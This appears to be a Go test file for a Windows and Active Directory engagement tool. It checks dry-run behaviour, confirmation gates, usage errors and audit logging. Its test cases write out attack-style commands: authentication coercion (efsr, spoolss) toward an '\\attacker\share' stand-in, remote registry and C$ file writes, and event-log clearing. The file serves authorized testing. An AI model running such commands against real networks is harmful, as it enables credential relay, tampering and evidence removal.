package winops

import (
	"bytes"
	"encoding/binary"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Ganron007/AD-IOE/internal/cli"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/testutil"
)

func extendedEngagementWS(t *testing.T) *corews.Workspace {
	t.Helper()
	w, err := corews.Init(filepath.Join(t.TempDir(), "eng.adioe"), corews.InitOptions{
		Name: "eng", Kind: corews.KindEngagement, Profile: "operate",
		Authorization: testutil.ValidAuthorization("ENG-X"),
		Scope:         corews.Scope{Hosts: []string{"10.0.0.5"}},
	})
	if err != nil {
		t.Fatal(err)
	}
	return w
}

func TestExtendedWinopsDryRunAndDenials(t *testing.T) {
	ws := extendedEngagementWS(t)
	base := []string{"-w", ws.Path(), "--authorized", "--dry-run", "--target", "10.0.0.5", "-u", "admin", "-p", "pw", "-d", "LAB"}
	cases := [][]string{
		{"reg", "set", "--path", `HKLM\Software\Adioe`, "--name", "Test", "--data", "hello"},
		{"reg", "create", "--path", `HKLM\Software\Adioe`},
		{"file", "put", "--share", "C$", "--remote", `\Temp\x.txt`, "--local", "local.txt"},
		{"file", "mv", "--share", "C$", "--remote", `\Temp\x.txt`, "--new", `\Temp\y.txt`},
		{"file", "mkdir", "--share", "C$", "--remote", `\Temp\Adioe`},
		{"coerce", "--method", "efsr", "--path", `\\attacker\share\file`},
		{"coerce", "--method", "spoolss", "--path", `\\attacker\share\printer`},
		{"rpc", "call", "--confirm", "--uuid", "12345678-1234-abcd-ef00-0123456789ab", "--pipe", `\spoolss`, "--opnum", "1", "--stub", "00"},
		{"admin", "dns", "--zone", "lab.local"},
		{"admin", "dhcp", "--kind", "options"},
		{"admin", "termsrv"},
		{"admin", "printers"},
		{"admin", "eventlog", "--channel", "System"},
	}
	for _, args := range cases {
		full := append(append([]string(nil), args...), base...)
		if code, out, errOut := run(t, full...); code != cli.ExitOK {
			t.Fatalf("%v dry-run exit=%d out=%q err=%q", args, code, out, errOut)
		}
	}
	for _, args := range [][]string{
		{"reg", "delete", "--path", `HKLM\Software\Adioe`, "--name", "Test"},
		{"file", "rm", "--share", "C$", "--remote", `\Temp\x.txt`},
		{"eventlog", "clear", "--channel", "System"},
	} {
		full := append(append([]string(nil), args...), base...)
		if code, _, _ := run(t, full...); code != cli.ExitPolicyDenied {
			t.Fatalf("%v without confirm exit=%d want 3", args, code)
		}
		confirmed := append([]string(nil), args...)
		confirmed = append(confirmed[:2], append([]string{"--confirm"}, confirmed[2:]...)...)
		full = append(confirmed, base...)
		if code, _, _ := run(t, full...); code != cli.ExitOK {
			t.Fatalf("%v confirmed dry-run exit=%d", args, code)
		}
	}
	if code, out, errOut := run(t, "admin", "catalog", "svcctl"); code != cli.ExitOK || !strings.Contains(out, "svcctl") {
		t.Fatalf("admin catalog exit=%d out=%q err=%q", code, out, errOut)
	}
	for _, args := range [][]string{
		{"reg"}, {"reg", "bad"}, {"reg", "set"}, {"file"}, {"file", "bad"}, {"file", "put"},
		{"coerce"}, {"eventlog"}, {"eventlog", "bad"}, {"rpc", "call"}, {"admin"}, {"admin", "bad"},
	} {
		if code, _, _ := run(t, args...); code != cli.ExitUsage {
			t.Errorf("%v exit=%d want 2", args, code)
		}
	}
	w, _ := corews.Open(ws.Path())
	audit, err := w.AuditEntries()
	if err != nil || len(audit) != len(cases)+3 {
		t.Fatalf("audit entries=%d want=%d err=%v", len(audit), len(cases)+3, err)
	}
	if res, err := w.Verify(); err != nil || !res.OK {
		t.Fatalf("verify: res=%+v err=%v", res, err)
	}
}

func TestEncodeRegistryValue(t *testing.T) {
	typ, data, err := encodeRegistryValue("sz", "hello")
	if err != nil || typ != 1 || string(data) != "h\x00e\x00l\x00l\x00o\x00\x00\x00" {
		t.Fatalf("sz: type=%d data=%x err=%v", typ, data, err)
	}
	typ, data, err = encodeRegistryValue("dword", "0x12345678")
	if err != nil || typ != 4 || binary.LittleEndian.Uint32(data) != 0x12345678 {
		t.Fatalf("dword: type=%d data=%x err=%v", typ, data, err)
	}
	typ, data, err = encodeRegistryValue("qword", "42")
	if err != nil || typ != 11 || binary.LittleEndian.Uint64(data) != 42 {
		t.Fatalf("qword: type=%d data=%x err=%v", typ, data, err)
	}
	typ, data, err = encodeRegistryValue("binary", "deadbeef")
	if err != nil || typ != 3 || !bytes.Equal(data, []byte{0xde, 0xad, 0xbe, 0xef}) {
		t.Fatalf("binary: type=%d data=%x err=%v", typ, data, err)
	}
	if _, _, err := encodeRegistryValue("bad", "x"); err == nil {
		t.Fatal("expected error for unknown registry type")
	}
}

func TestAdminRPCRequiresConfirmAndValidOpnum(t *testing.T) {
	ws := extendedEngagementWS(t)
	base := []string{"admin", "rpc", "--interface", "winreg", "--opnum", "0", "--stub", "00", "-w", ws.Path(), "--authorized", "--dry-run", "--target", "10.0.0.5"}
	if code, _, _ := run(t, base...); code != cli.ExitPolicyDenied {
		t.Fatalf("admin rpc without confirm exit=%d want 3", code)
	}
	confirmed := append([]string(nil), base...)
	confirmed = append(confirmed[:2], append([]string{"--confirm"}, confirmed[2:]...)...)
	if code, _, errOut := run(t, confirmed...); code != cli.ExitOK {
		t.Fatalf("admin rpc confirmed dry-run exit=%d err=%q", code, errOut)
	}
	overflow := append([]string(nil), confirmed...)
	for i, arg := range overflow {
		if arg == "--opnum" {
			overflow[i+1] = "65536"
			break
		}
	}
	if code, _, _ := run(t, overflow...); code != cli.ExitUsage {
		t.Fatalf("admin rpc oversized opnum exit=%d want 2", code)
	}
}
